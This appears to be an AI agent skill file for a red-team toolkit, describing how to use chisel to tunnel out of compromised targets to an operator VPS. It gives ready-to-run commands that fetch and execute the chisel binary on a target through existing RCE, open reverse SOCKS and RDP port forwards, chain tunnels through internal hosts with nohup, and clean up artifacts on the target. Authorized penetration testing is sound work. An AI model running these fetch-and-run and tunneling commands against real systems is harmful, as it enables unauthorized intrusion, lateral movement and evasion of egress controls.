---
name: chisel-tunnel
description: chisel tunneling: multiplexed HTTP/WebSocket tunnel that reliably traverses egress restrictions and reverse proxies
whenToUse: When suo5 is unavailable (no WebShell entry point), when the target only permits outbound HTTP, or when port forwarding or stable SOCKS proxying is needed
role: internal
enabled: true
---

# chisel (HTTP Tunneling / Port Forwarding)

> **Load VPS settings first**: All `$REDTEAM_VPS_HOST` / `$VPS_USER` values in this skill come from local configuration,
> initially written to `$DSH_HOME/.env` by `bash $DSH_HOME/redteam/setup.sh`. Source it before running commands:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If not yet configured, run `setup.sh` once (skill `redteam-setup`). It also validates SSH connectivity and the payload service.

`chisel` encapsulates TCP traffic over **HTTP/WebSocket**, making it well suited for **traversing 80/443-only egress policies and reverse proxies**.
Comparison with `suo5`:

| | suo5 | chisel |
| --- | --- | --- |
| Entry prerequisite | **Requires a WebShell** (HTTP channel) | **Only requires command execution** (ability to run a binary) |
| Transport | Long-lived HTTP connection (blends with normal requests) | HTTP/WebSocket (upgrade) |
| Strengths | Entering internal networks from a web foothold; reusable by the operator | Entering internal networks from shell/RCE footholds; flexible port forwarding |
| Noise | Low (looks like ordinary web requests) | Low–medium (WebSocket signature is slightly more distinct) |

**Selection rule**: If a WebShell is available → prefer `suo5-tunnel`; if you only have command execution/RCE or need precise port forwarding → use `chisel`.

## Local Binary

| File | Path |
| --- | --- |
| chisel (Linux amd64; single binary for both server and client) | `$DSH_HOME/redteam/toolkit/chisel/chisel` (v1.12.0) |

Also synced to the VPS payload directory: `http://$REDTEAM_VPS_HOST:9100/` (can be fetched directly from the target via `curl`).

## 1. Reverse SOCKS (Most Common: Target Connects Out to Us)

```bash
# 1) Start the server on our VPS (run inside tmux so it survives SSH disconnects)
tmux new -s chisel
$DSH_HOME/redteam/toolkit/chisel/chisel server -p 9443 --reverse --socks5
#    --reverse  Allow clients to register reverse tunnels
#    --socks5   Enable built-in SOCKS5 (usable once a client connects)
#    Optional hardening: --auth user:pass   Require authentication to prevent unauthorized use after port scans
#    Optional decoy: --backend http://127.0.0.1:80   Forward non-tunnel HTTP traffic to a local site

# 2) Start the client on the target (via existing RCE/command execution; stage the binary first)
curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c
/tmp/c client $REDTEAM_VPS_HOST:9443 R:socks
#    R:socks = reverse SOCKS; once connected, VPS port 1080 serves as the internal SOCKS5 entry point

# 3) Access the internal network locally via the VPS SOCKS proxy
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
#    Write to runs/proxychains-1080.conf: socks5 $REDTEAM_VPS_HOST 1080
#    ⛔ Never modify system /etc/proxychains4.conf; use -f to point to a temporary config under runs/
```

## 2. Reverse Port Forwarding (Expose a Specific Internal Port Externally)

```bash
# Target side: forward internal 10.0.0.5:3389 to VPS port 13389
/tmp/c client $REDTEAM_VPS_HOST:9443 R:13389:10.0.0.5:3389
# Local side: connecting to VPS:13389 reaches internal 3389 directly
rdesktop $REDTEAM_VPS_HOST:13389
```

## 3. Forward SOCKS (When the Target Is Directly Reachable from Our Side)

```bash
# Start server on the target
/tmp/c server -p 9443 --socks5
# Connect client from our side for local forwarding
chisel client <target>:9443 1080:socks
# Then point proxychains to 127.0.0.1:1080
```

## 4. Multi-Hop / Chaining

```bash
# Given an existing tunnel A (suo5 -> 127.0.0.1:1080), launch chisel on internal host B through A
proxychains4 -f runs/proxychains-1080.conf \
  ssh user@10.0.0.6 "curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c && nohup /tmp/c client $REDTEAM_VPS_HOST:9443 R:socks2 &"
# Each hop expands reachability; register the tunnel and reachable subnets at every layer
```

## 5. Discipline and Operational Hygiene

1. **Always run inside `tmux` / `nohup`**: otherwise the tunnel drops when the session disconnects (`nohup ... &` or `tmux`).
2. **Enable server authentication**: chisel servers on public VPS hosts get port-scanned. Use `--auth user:pass` and stop them with `pkill` when done.
3. **Port selection**: avoid 80/443 (often occupied by other VPS services). Use high ports such as 9443/8443 and **allow them in the VPS security group**.
4. **Clean up target-side artifacts**: `/tmp/c` can be removed after use; do not drop binaries in conspicuous paths.
5. **Never pass off a self-hosted VPS proxy as a "breach"**: specify the exact target-side endpoint in `entry_kind` when registering a tunnel (see below).

## 6. Output and Ingestion (Mandatory)

1. **Register the tunnel with `redteam_tunnel_add`** and populate all fields:
   - `kind`: `chisel`;
   - `listen`: **usable listening address for the operator** (e.g., `$REDTEAM_VPS_HOST:1080` or `127.0.0.1:1080`);
   - `entry`: target-side entry point (e.g., `/tmp/c client on 10.0.0.6 -> VPS:9443`);
   - `reach`: **reachable subnets** (e.g., `10.0.0.0/24`; populate only after live verification, never guess);
   - `entry_kind`: must be `target-outbound` (target reverses out or runs chisel client on target), `target-http` (via target WebShell), or `target-agent` (via controlled process on target);
     ⛔ if the proxy runs solely on your own VPS, record `self-only` — **it will be marked as "not counted as a breach"**;
   - `command`: full verbatim command (both server and client sides).
2. **Verify connectivity live**: run `curl --socks5-hostname <listen> http://<internal-target>/` or `proxychains4 -f ... curl ...`; the tunnel is established only after this succeeds, then update status via `redteam_session_check`.
3. **Scoring**: once the tunnel reaches the internal network → `redteam_score_hit` (`boundary`, with `evidence` formatted as `"tunnel-address|reachable-subnet|verified-internal-target"`);
   lateral movement to another host through it → `server-host`.
4. **Handoff to operator**: provide copy-pasteable config — `socks5://<listen>` (or instructions to forward to the operator's machine via `ssh -D` / frp), clearly stating the listening address/port and confirming that this tunnel crosses the target boundary.
5. Log each key action with `redteam_chain_add` (`stage_code=boundary-logical`), verbatim command in `tool`, and response summary in `result`.
